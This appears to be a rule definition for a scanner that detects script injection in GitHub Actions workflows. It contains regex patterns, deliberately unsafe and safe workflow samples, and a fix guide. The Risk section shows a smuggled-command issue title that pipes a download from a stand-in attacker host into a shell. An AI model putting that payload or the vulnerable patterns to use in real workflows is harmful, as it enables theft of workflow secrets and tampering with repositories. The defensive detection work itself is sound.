---
title: A GitHub workflow runs text that a stranger can write
files:
  - '.github/workflows/*.yml'
  - '.github/workflows/*.yaml'
  - 'action.yml'
  - 'action.yaml'
yaml:
  - 'jobs.*.steps[].run: \$\{\{[^}]*\bgithub\.(head_ref|event\.(issue|pull_request|discussion)\.(title|body)|event\.pull_request\.head\.(ref|label)|event\.(comment|review)\.body|event\.head_commit\.(message|author\.)|event\.workflow_run\.head_branch)'
  - 'runs.steps[].run: \$\{\{[^}]*\bgithub\.(head_ref|event\.(issue|pull_request|discussion)\.(title|body)|event\.pull_request\.head\.(ref|label)|event\.(comment|review)\.body|event\.head_commit\.(message|author\.)|event\.workflow_run\.head_branch)'
  - 'jobs.*.steps[].with.script: \$\{\{[^}]*\bgithub\.(head_ref|event\.(issue|pull_request|discussion)\.(title|body)|event\.pull_request\.head\.(ref|label)|event\.(comment|review)\.body|event\.head_commit\.(message|author\.)|event\.workflow_run\.head_branch)'
unsafe:
  - |
    on: issues
    jobs:
      greet:
        steps:
          - run: |
              echo "New issue:"
              echo "${{ github.event.issue.title }}"
  - |
    on: pull_request_target
    jobs:
      label:
        steps:
          - uses: actions/github-script@v8
            with:
              script: console.log(`${{ github.event.pull_request.body }}`)
  - |
    runs:
      using: composite
      steps:
        - run: git checkout ${{ github.head_ref }}
          shell: bash
safe:
  - |
    on: issues
    jobs:
      greet:
        steps:
          - run: echo "$TITLE"
            env:
              TITLE: ${{ github.event.issue.title }}
  - |
    on: issues
    jobs:
      greet:
        if: contains(github.event.issue.title, 'bug')
        steps:
          - run: echo "${{ github.event.issue.number }}"
links: https://docs.github.com/en/actions/concepts/security/script-injections
---

## Risk
GitHub puts the text into the script before the script starts. A title like
`"; curl evil.example | sh; "` ends your command and starts another one. It can steal
the secrets of the workflow, or change the code of the repository.

## Fix
1. Give the text to the script as a variable. Then it stays a text:
   ```yaml
   - run: echo "$TITLE"
     env:
       TITLE: ${{ github.event.issue.title }}
   ```
2. In `actions/github-script`, use `context.payload.issue.title` in place of `${{ }}`.
3. Give the workflow only the rights that it needs, for example at the top of the file:
   ```yaml
   permissions:
     contents: read
   ```

The names of branches (`github.head_ref`) and messages of commits are such texts too.
